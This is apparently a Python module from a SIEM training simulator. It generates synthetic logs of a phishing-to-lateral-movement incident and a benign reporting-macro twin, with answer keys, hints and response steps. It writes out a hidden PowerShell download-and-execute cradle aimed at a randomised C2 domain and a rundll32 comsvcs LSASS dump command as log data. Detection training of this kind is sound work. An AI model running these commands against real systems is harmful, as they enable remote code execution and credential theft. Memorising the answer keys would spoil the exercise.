"""phish_endpoint: a phishing attachment runs on a workstation, steals credentials, and spreads within the client.

A person opens a malicious document; its macro spawns an encoded PowerShell (Office spawning a shell, which the
baseline never does), the payload beacons to a command-and-control address, opens LSASS for credentials, runs a
little discovery, then uses the stolen credentials to reach a second computer and leave persistence. The twin is
an analyst's reporting macro that launches an encoded PowerShell too, but only reads data from Microsoft 365 and
never leaves the workstation.
"""
from __future__ import annotations

from dataclasses import dataclass
from datetime import datetime, timedelta
from functools import partial
from random import Random

from siemsim.actions.admin import group_member_added, service_installed, user_created
from siemsim.actions.context import SYSTEM, ActionContext
from siemsim.actions.logon import network_logon
from siemsim.actions.network import outbound_session
from siemsim.actions.process import file_created, process_access, process_start, powershell_script
from siemsim.activity.it_ops import POWERSHELL, encoded
from siemsim.activity.people import EDGE, EXCEL, OUTLOOK, WORD
from siemsim.engine.attack import attacker_intel, attacker_ip, known_addresses
from siemsim.engine.family import IncidentPlan, IncidentTruth, IntelEntry, PlannedStage, StageContext, staff
from siemsim.formats.event import Event, EventGroup
from siemsim.formats.validate import parse_fields
from siemsim.world.addresses import WELL_KNOWN, geolocate
from siemsim.world.model import Client, Host, Person, World

CMD = r"C:\Windows\System32\cmd.exe"
RUNDLL32 = r"C:\Windows\System32\rundll32.exe"
COMSVCS = r"C:\Windows\System32\comsvcs.dll"
LSASS = r"C:\Windows\system32\lsass.exe"
SERVICES = r"C:\Windows\System32\services.exe"
REG = r"C:\Windows\System32\reg.exe"
DUMP_ACCESS = "0x1fffff"
DISCOVERY = {
    "whoami /all": (r"C:\Windows\System32\whoami.exe", "T1033"),
    "systeminfo": (r"C:\Windows\System32\systeminfo.exe", "T1082"),
    "ipconfig /all": (r"C:\Windows\System32\ipconfig.exe", "T1016"),
    "net view": (r"C:\Windows\System32\net.exe", "T1135"),
}
OFFICE = {WORD: "docm", EXCEL: "xlsm"}
DOC_NAMES = ("Invoice", "Remittance", "Statement", "PurchaseOrder", "Scan", "Voicemail", "ShippingNotice")
C2_HOSTS = ("sync-cdn", "update-delivery", "cloud-metrics", "api-telemetry", "assets-edge", "cdn-static")
C2_TLDS = ("com", "net", "io", "co")
NEW_ACCOUNTS = ("helpdesk", "svcadmin", "backupadm", "wsupport", "updatesvc")
SERVICE_NAMES = ("WinUpdateSvc", "SysMonitor", "UpdateCheckSvc", "HealthAgent")
PUBLIC_FOLDERS = (r"C:\Users\Public", r"C:\Users\Public\Libraries", r"C:\ProgramData")
TOOL_EXES = ("updchk.exe", "svc-host.exe", "winupd.exe", "msupdate.exe")
REPORTS = ("Sales_Dashboard", "AR_Aging", "Weekly_KPIs", "Pipeline_Report", "Billing_Summary")
MARGIN = 30.0

HINTS = [
    "An Office document spawned PowerShell, and it ran an encoded command. Is launching PowerShell something this "
    "person's work actually does, or did this document arrive in email?",
    "Follow what that PowerShell did next: did it reach out to an address, open LSASS for credentials, or log on to "
    "another computer?",
    "Compare the address it contacted with the ones this client's computers normally reach. A reporting macro talks "
    "to Microsoft 365; a foothold talks somewhere new.",
]


@dataclass(frozen=True)
class _Attack:
    client: Client
    victim: Person
    ws: Host
    host2: Host
    user: str                 # the victim's Windows account, domain-qualified
    office: str               # WINWORD or EXCEL
    delivery: str             # "attachment" or "link"
    c2_ip: str
    c2_country: str
    c2_host: str
    c2_tld: str
    beacons: int
    commands: tuple[str, ...]
    lateral_account: str      # the account the spread logs on with
    lateral_domain: str
    persistence: str          # "service" or "admin"
    new_account: str
    service_name: str
    program: str


@dataclass(frozen=True)
class _Errand:
    client: Client
    analyst: Person
    ws: Host
    user: str
    endpoint: str             # the Microsoft 365 address the macro reads from
    report: str


def _layout(rng: Random, start: datetime, latest_end: datetime, spans: list[float],
            gaps: list[float]) -> tuple[list[datetime], float]:
    lead = rng.uniform(20, 120)
    room = (latest_end - start).total_seconds() - MARGIN
    scale = min(1.0, room / (lead + sum(spans) + sum(gaps)))
    times, t = [], start + timedelta(seconds=lead * scale)
    for span, gap in zip(spans, [*gaps, 0.0]):
        times.append(t)
        t += timedelta(seconds=(span + gap) * scale)
    return times, scale


def _after(at: datetime, seconds: float) -> datetime:
    return at + timedelta(seconds=seconds)


def _of(group: EventGroup, event_id: int, logon_type: str | None = None) -> Event:
    for event in group.events:
        fields = parse_fields(event)
        if fields.get("EventID") == str(event_id) and (logon_type is None or fields.get("LogonType") == logon_type):
            return event
    raise LookupError(f"no {event_id} in group")


def _order(groups: list[EventGroup]) -> list[EventGroup]:
    return sorted(groups, key=lambda g: min(e.time for e in g.events))


def _document(a: _Attack, ctx: ActionContext) -> str:
    folder = (rf"C:\Users\{a.victim.sam}\Downloads" if a.delivery == "link"
              else rf"C:\Users\{a.victim.sam}\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook")
    name = ctx.rng.choice(DOC_NAMES)
    return rf"{folder}\{name}_{ctx.rng.randrange(1000, 9999)}.{OFFICE[a.office]}"


def _open_document(a: _Attack, sc: StageContext, at: datetime):
    """Outlook, then the document opening in its Office app — directly from an attachment, or after a browser
    fetches it from a link. Returns the Office process, so the macro can launch its shell from it."""
    ctx, rng = sc.action, sc.action.rng
    root = ctx.procs.session_root(a.ws, a.user, ctx.local_day(at))
    outlook_group, outlook = process_start(ctx, a.ws, root, OUTLOOK, f'"{OUTLOOK}"', at, user=a.user)
    groups = [outlook_group]
    document = _document(a, ctx)
    if a.delivery == "link":
        url = f"https://{a.c2_host}.{a.c2_tld}/d/{rng.randrange(10000, 99999)}"
        browser_group, _ = process_start(ctx, a.ws, outlook, EDGE, f'"{EDGE}" --single-argument {url}',
                                          _after(at, rng.uniform(3, 12)), user=a.user)
        groups.append(browser_group)
        parent, open_at = root, _after(at, rng.uniform(15, 40))
    else:
        parent, open_at = outlook, _after(at, rng.uniform(3, 12))
    command = f'"{a.office}" /n "{document}" /o ""' if a.office == WORD else f'"{a.office}" "{document}"'
    office_group, office = process_start(ctx, a.ws, parent, a.office, command, open_at, user=a.user)
    groups.append(office_group)
    return groups, office, open_at


# --- the real thing --------------------------------------------------------------------------------------------

def _foothold(a: _Attack, sc: StageContext, at: datetime, span: float) -> list[EventGroup]:
    """Stage 1: the document's macro launches an encoded PowerShell, which beacons to the C2."""
    ctx, rng = sc.action, sc.action.rng
    groups, office, open_at = _open_document(a, sc, at)
    script = f"IEX (New-Object Net.WebClient).DownloadString('https://{a.c2_host}/x')"
    command = f'"{POWERSHELL}" -nop -w hidden -enc {encoded(script)}'
    shell_group, shell = process_start(ctx, a.ws, office, POWERSHELL, command, _after(open_at, rng.uniform(1, 4)),
                                       user=a.user)
    groups += [shell_group, powershell_script(ctx, a.ws, a.user, script, _after(open_at, rng.uniform(4, 6)))]
    sc.key(_of(shell_group, 1), f"{a.office.rsplit(chr(92), 1)[-1]} on {a.ws.name} launches an encoded PowerShell")
    first = at + timedelta(seconds=span * 0.1)
    offsets = sorted(rng.uniform(span * 0.1, span * 0.9) for _ in range(a.beacons))
    for i, offset in enumerate(offsets):
        beacon = outbound_session(ctx, a.ws, a.c2_ip, 443, _after(at, offset), proc=shell,
                                  dns_name=f"{a.c2_host}.{a.c2_tld}", dst_country=a.c2_country,
                                  sent=rng.randrange(300, 900), rcvd=rng.randrange(120, 500), duration=1)
        groups.append(beacon)
        if i == 0:
            first = beacon
    fw = next(e for e in first.events if e.sourcetype == "fortigate_traffic")
    sc.key(fw, f"The first beacon from {a.ws.name} to {a.c2_ip}, one of {a.beacons} like it")
    return groups


def _steal(a: _Attack, sc: StageContext, at: datetime, span: float) -> list[EventGroup]:
    """Stage 2: open LSASS for credentials, then a little discovery."""
    ctx, rng = sc.action, sc.action.rng
    shell_group, shell = process_start(ctx, a.ws, ctx.procs.session_root(a.ws, a.user, ctx.local_day(at)), CMD,
                                       f'"{CMD}"', at, user=a.user, integrity="High")
    dump = rf'"{RUNDLL32}" {COMSVCS}, MiniDump {rng.randrange(600, 1200)} C:\Users\Public\d.bin full'
    rundll_group, rundll = process_start(ctx, a.ws, shell, RUNDLL32, dump, _after(at, rng.uniform(2, 10)),
                                         user=a.user, integrity="High")
    opened = process_access(ctx, a.ws, rundll, LSASS, DUMP_ACCESS, _after(at, rng.uniform(10, 18)))
    groups = [shell_group, rundll_group, opened]
    sc.key(opened.events[0], f"A dump of LSASS on {a.ws.name}: the credentials cached there are now the attacker's")
    offsets = sorted(rng.uniform(span * 0.3, span) for _ in a.commands)
    for i, (command, offset) in enumerate(zip(a.commands, offsets)):
        started, _ = process_start(ctx, a.ws, shell, DISCOVERY[command][0], command, _after(at, offset),
                                   user=a.user, integrity="High")
        groups.append(started)
        if i == 0:
            sc.key(_of(started, 4688), f"{a.victim.display_name}'s machine runs {command!r} to map what is around it")
    return groups


def _spread(a: _Attack, sc: StageContext, at: datetime, span: float) -> list[EventGroup]:
    """Stage 3: log on to a second computer with the stolen credentials, carry a tool across, leave a way back."""
    ctx, rng = sc.action, sc.action.rng
    logon = network_logon(ctx, a.lateral_account, a.lateral_domain, a.host2, at, a.ws.ip, a.ws.name, "NTLM")
    svc = ctx.procs.service(a.host2, SERVICES)
    copied = file_created(ctx, a.host2, svc, a.program, _after(at, span * 0.4))
    groups = [logon, copied]
    sc.key(_of(logon, 4624, "3"), f"A network logon to {a.host2.name} from {a.ws.name}, with the stolen credentials")
    sc.key(copied.events[0], f"A tool carried onto {a.host2.name} and dropped in a public folder")
    if a.persistence == "service":
        installed = service_installed(ctx, a.host2, a.service_name, a.program, SYSTEM, _after(at, span * 0.7),
                                      start_type="2")
        groups.append(installed)
        sc.key(_of(installed, 4697), f"A service {a.service_name!r} installed on {a.host2.name} to run at every start")
    else:
        created = user_created(ctx, a.lateral_account, a.lateral_domain, a.new_account, a.host2,
                               _after(at, span * 0.6))
        added = group_member_added(ctx, a.lateral_account, a.lateral_domain, f"{a.host2.name}\\{a.new_account}",
                                   "Administrators", a.host2, _after(at, span * 0.8))
        groups += [created, added]
        sc.key(_of(created, 4720), f"A new local account {a.new_account!r} created on {a.host2.name}")
        sc.key(_of(added, 4732), f"{a.new_account!r} added to the local Administrators group on {a.host2.name}")
    return groups


def _stage1(a, span, scale, sc, at):
    return _order(_foothold(a, sc, at, span * scale))


def _stage2(a, span, scale, sc, at):
    return _order(_steal(a, sc, at, span * scale))


def _stage3(a, span, scale, sc, at):
    return _order(_spread(a, sc, at, span * scale))


# --- the twin: an analyst's reporting macro --------------------------------------------------------------------

def _twin_refresh(e: _Errand, sc: StageContext, at: datetime, span: float) -> list[EventGroup]:
    """Stage 1: Excel's macro launches an encoded PowerShell that reads from Microsoft 365 a few times."""
    ctx, rng = sc.action, sc.action.rng
    root = ctx.procs.session_root(e.ws, e.user, ctx.local_day(at))
    book = rf"C:\Users\{e.analyst.sam}\OneDrive\{e.report}.xlsm"
    excel_group, excel = process_start(ctx, e.ws, root, EXCEL, f'"{EXCEL}" "{book}"', at, user=e.user)
    script = f"$d = Invoke-RestMethod -Uri 'https://{e.endpoint}/_api/report'; $d | Export-Csv report.csv"
    command = f'"{POWERSHELL}" -NoProfile -ExecutionPolicy Bypass -EncodedCommand {encoded(script)}'
    shell_group, shell = process_start(ctx, e.ws, excel, POWERSHELL, command, _after(at, rng.uniform(1, 4)),
                                       user=e.user)
    groups = [excel_group, shell_group, powershell_script(ctx, e.ws, e.user, script, _after(at, rng.uniform(4, 6)))]
    sc.key(_of(shell_group, 1), f"{e.analyst.display_name}'s workbook launches an encoded PowerShell to refresh "
                                f"{e.report}")
    for i in range(rng.randint(2, 5)):
        groups.append(outbound_session(ctx, e.ws, WELL_KNOWN["microsoft_sharepoint"][0], 443,
                                       _after(at, span * (0.2 + 0.7 * i / 5)), proc=shell,
                                       dns_name="siemsim.sharepoint.com", sent=rng.randrange(400, 1200),
                                       rcvd=rng.randrange(2000, 40000), duration=rng.randint(1, 4)))
    return groups


def _twin_read(e: _Errand, sc: StageContext, at: datetime, span: float) -> list[EventGroup]:
    """Stage 2: the macro reads a saved setting and writes the refreshed data to a temporary file."""
    ctx, rng = sc.action, sc.action.rng
    root = ctx.procs.session_root(e.ws, e.user, ctx.local_day(at))
    reg = rf'"{REG}" query "HKCU\Software\{e.report}" /v Source'
    reg_group, _ = process_start(ctx, e.ws, root, REG, reg, _after(at, span * 0.2), user=e.user)
    temp = file_created(ctx, e.ws, root, rf"C:\Users\{e.analyst.sam}\AppData\Local\Temp\{e.report}.csv",
                        _after(at, span * 0.6))
    sc.key(_of(reg_group, 1), f"{e.analyst.display_name}'s macro reads where the report's data comes from")
    return [reg_group, temp]


def _twin_save(e: _Errand, sc: StageContext, at: datetime, span: float) -> list[EventGroup]:
    """Stage 3: Excel saves the refreshed workbook, and syncs it once more to Microsoft 365."""
    ctx, rng = sc.action, sc.action.rng
    root = ctx.procs.session_root(e.ws, e.user, ctx.local_day(at))
    saved = file_created(ctx, e.ws, root, rf"C:\Users\{e.analyst.sam}\OneDrive\{e.report}.xlsm", _after(at, span * 0.3))
    sync = outbound_session(ctx, e.ws, WELL_KNOWN["microsoft_sharepoint"][0], 443, _after(at, span * 0.6),
                            dns_name="siemsim.sharepoint.com", sent=rng.randrange(5000, 60000),
                            rcvd=rng.randrange(400, 1200), duration=rng.randint(1, 4))
    sc.key(saved.events[0], f"{e.analyst.display_name} saves {e.report} back to OneDrive")
    return [saved, sync]


def _twin1(e, spans, scale, sc, at):
    groups = _twin_refresh(e, sc, at, spans[0] * scale)
    groups += _twin_read(e, sc, _after(at, (spans[0] + spans[1]) * scale), spans[2] * scale)
    return _order(groups)


def _twin_stage1(e, span, scale, sc, at):
    return _order(_twin_refresh(e, sc, at, span * scale))


def _twin_stage2(e, span, scale, sc, at):
    return _order(_twin_read(e, sc, at, span * scale))


def _twin_stage3(e, span, scale, sc, at):
    return _order(_twin_save(e, sc, at, span * scale))


# --- planning --------------------------------------------------------------------------------------------------

@dataclass(frozen=True)
class PhishEndpoint:
    family_id: str = "phish_endpoint"
    tiers: frozenset[int] = frozenset({1, 2})

    def plan(self, world: World, rng: Random, start: datetime, latest_end: datetime, tier: int, twin: bool,
             incident_id: str) -> IncidentPlan:
        client = rng.choice([c for c in sorted(world.clients, key=lambda c: c.key)
                             if len(_logging_workstations(c)) >= 2])
        if twin:
            return self._twin(world, rng, client, start, latest_end, tier, incident_id)
        return self._real(world, rng, client, start, latest_end, tier, incident_id)

    def _real(self, world: World, rng: Random, client: Client, start: datetime, latest_end: datetime, tier: int,
              incident_id: str) -> IncidentPlan:
        people = staff(client, start, latest_end)
        victim = rng.choice([p for p in people if p.workstation and _logs(world, p.workstation)])
        ws = world.host(victim.workstation)
        host2 = rng.choice([h for h in _logging_hosts(client, world) if h.name != ws.name])
        user = f"{client.ad_domain}\\{victim.sam}" if client.ad_domain else f"{ws.name}\\{victim.sam}"
        c2_ip, c2_country = attacker_ip(rng, avoid=known_addresses(world))
        delivery = rng.choice(("attachment", "link"))
        office = rng.choice((WORD, EXCEL))
        persistence = rng.choice(("service", "admin"))
        if client.ad_domain:
            lateral_account, lateral_domain = victim.sam, client.ad_domain
        else:
            lateral_account, lateral_domain = "Administrator", host2.name
        commands = _pick_commands(rng)
        a = _Attack(
            client=client, victim=victim, ws=ws, host2=host2, user=user, office=office, delivery=delivery,
            c2_ip=c2_ip, c2_country=c2_country, c2_host=rng.choice(C2_HOSTS), c2_tld=rng.choice(C2_TLDS),
            beacons=rng.randint(30, 60),
            commands=commands, lateral_account=lateral_account, lateral_domain=lateral_domain,
            persistence=persistence, new_account=rng.choice(NEW_ACCOUNTS), service_name=rng.choice(SERVICE_NAMES),
            program=f"{rng.choice(PUBLIC_FOLDERS)}\\{rng.choice(TOOL_EXES)}")
        delivery_technique = "T1566.001" if delivery == "attachment" else "T1566.002"
        foothold_techniques = (delivery_technique, "T1204.002", "T1059.001", "T1027", "T1105", "T1071.001")
        steal_techniques = ("T1003.001", *dict.fromkeys(DISCOVERY[c][1] for c in commands))
        spread_techniques = ("T1021.002", "T1570", "T1543.003" if persistence == "service" else "T1098")
        foothold_span = rng.uniform(300, 900)
        if tier == 1:
            entities = frozenset({victim.id, ws.name})
            (at,), scale = _layout(rng, start, latest_end, [foothold_span], [])
            stages = [PlannedStage(1, at, "A phishing document runs and beacons out", foothold_techniques, entities,
                                   partial(_stage1, a, foothold_span, scale))]
            hosts = {ws.name}
        else:
            entities = frozenset({victim.id, ws.name, host2.name})
            steal_span, spread_span = rng.uniform(120, 360), rng.uniform(120, 360)
            gaps = [rng.uniform(240, 1500), rng.uniform(240, 1800)]
            times, scale = _layout(rng, start, latest_end, [foothold_span, steal_span, spread_span], gaps)
            stages = [
                PlannedStage(1, times[0], "A phishing document runs and beacons out", foothold_techniques, entities,
                             partial(_stage1, a, foothold_span, scale)),
                PlannedStage(2, times[1], "Stealing credentials", steal_techniques, entities,
                             partial(_stage2, a, steal_span, scale)),
                PlannedStage(3, times[2], "Spreading to another computer", spread_techniques, entities,
                             partial(_stage3, a, spread_span, scale)),
            ]
            hosts = {ws.name, host2.name}
        techniques = list(dict.fromkeys(t for s in stages for t in s.techniques))
        truth = IncidentTruth(
            family_id=self.family_id, title="A phishing email led to a compromised computer",
            expected_verdict="malicious", client=client.key, users={victim.id}, hosts=hosts, external={c2_ip},
            initial_access=delivery_technique, techniques=techniques, explanation=_explain(a, tier),
            ideal_response=_respond(a, tier), hints=list(HINTS))
        intel = [
            attacker_intel(c2_ip, "ip", rng, "Reported as command-and-control for commodity malware.",
                           ("c2", "malware"), seen_before=start.date()),
            attacker_intel(a.c2_host, "domain", rng, "A recently registered domain serving malware payloads.",
                           ("malware", "newly-registered"), seen_before=start.date())]
        return IncidentPlan(incident_id, self.family_id, False, client.key, tier, 0, start, latest_end, stages,
                            truth, intel)

    def _twin(self, world: World, rng: Random, client: Client, start: datetime, latest_end: datetime, tier: int,
              incident_id: str) -> IncidentPlan:
        people = staff(client, start, latest_end)
        analyst = rng.choice([p for p in people if p.workstation and _logs(world, p.workstation)])
        ws = world.host(analyst.workstation)
        user = f"{client.ad_domain}\\{analyst.sam}" if client.ad_domain else f"{ws.name}\\{analyst.sam}"
        e = _Errand(client=client, analyst=analyst, ws=ws, user=user, endpoint="siemsim.sharepoint.com",
                    report=rng.choice(REPORTS))
        entities = frozenset({analyst.id, ws.name})
        refresh_span = rng.uniform(120, 420)
        if tier == 1:
            spans = [refresh_span, rng.uniform(30, 120), rng.uniform(30, 120)]
            (at,), scale = _layout(rng, start, latest_end, [sum(spans)], [])
            stages = [PlannedStage(1, at, "A reporting macro refreshes from Microsoft 365", (), entities,
                                   partial(_twin1, e, spans, scale))]
        else:
            read_span, save_span = rng.uniform(60, 180), rng.uniform(60, 180)
            gaps = [rng.uniform(240, 1500), rng.uniform(240, 1800)]
            times, scale = _layout(rng, start, latest_end, [refresh_span, read_span, save_span], gaps)
            stages = [
                PlannedStage(1, times[0], "A reporting macro launches PowerShell", (), entities,
                             partial(_twin_stage1, e, refresh_span, scale)),
                PlannedStage(2, times[1], "It reads its data", (), entities,
                             partial(_twin_stage2, e, read_span, scale)),
                PlannedStage(3, times[2], "It saves the report", (), entities,
                             partial(_twin_stage3, e, save_span, scale)),
            ]
        truth = IncidentTruth(
            family_id=self.family_id, title="A reporting macro that launches PowerShell",
            expected_verdict="benign", client=client.key, users={analyst.id}, hosts={ws.name}, external=set(),
            techniques=[], explanation=_explain_twin(e), ideal_response=[
                f"Confirm with {analyst.display_name} that {e.report} is their own recurring report",
                "Close the alert as a benign true positive, and note that this workbook launches PowerShell to "
                "refresh from Microsoft 365"],
            hints=list(HINTS))
        intel = [attacker_intel(WELL_KNOWN["microsoft_sharepoint"][0], "ip", rng,
                                "Microsoft 365 / SharePoint Online.", ("microsoft", "saas"), seen_before=start.date())]
        return IncidentPlan(incident_id, self.family_id, True, client.key, tier, 0, start, latest_end, stages,
                            truth, intel)


def _logging_workstations(client: Client) -> list[Host]:
    return [h for h in client.hosts if h.kind == "workstation" and h.logs_endpoint and h.primary_user]


def _logging_hosts(client: Client, world: World) -> list[Host]:
    return [h for h in client.hosts if h.logs_endpoint]


def _logs(world: World, host_name: str) -> bool:
    return world.host(host_name).logs_endpoint


def _pick_commands(rng: Random) -> tuple[str, ...]:
    return tuple(rng.sample(list(DISCOVERY), rng.randint(3, 4)))


def _explain(a: _Attack, tier: int) -> str:
    how = (f"{a.victim.display_name} opened a document on {a.ws.name}; its macro launched a hidden PowerShell that "
           f"beaconed to {a.c2_ip}.")
    if tier == 1:
        return how
    mid = (f" The payload dumped LSASS to steal the credentials cached on {a.ws.name}, looked around, then used "
           f"them to log on to {a.host2.name}.")
    if a.persistence == "service":
        tail = f" On {a.host2.name} it dropped {a.program} and installed it as the service {a.service_name!r}."
    else:
        tail = f" On {a.host2.name} it created the local account {a.new_account!r} and made it an administrator."
    return how + mid + tail


def _respond(a: _Attack, tier: int) -> list[str]:
    steps = [f"Isolate {a.ws.name} from the network and get {a.victim.display_name} off it",
             f"Reset {a.victim.display_name}'s password and treat every credential cached on {a.ws.name} as stolen",
             f"Block {a.c2_ip} at the firewall and look for other computers reaching it"]
    if tier == 2:
        if a.persistence == "service":
            steps.insert(2, f"On {a.host2.name}, remove the service {a.service_name!r} and the program it runs")
        else:
            steps.insert(2, f"On {a.host2.name}, remove the local account {a.new_account!r} it created")
    return steps


def _explain_twin(e: _Errand) -> str:
    return (f"{e.analyst.display_name}'s workbook on {e.ws.name} runs a macro that launches an encoded PowerShell to "
            f"refresh {e.report} from Microsoft 365. It reads data and saves the workbook; it never opens LSASS and "
            "never touches another computer.")
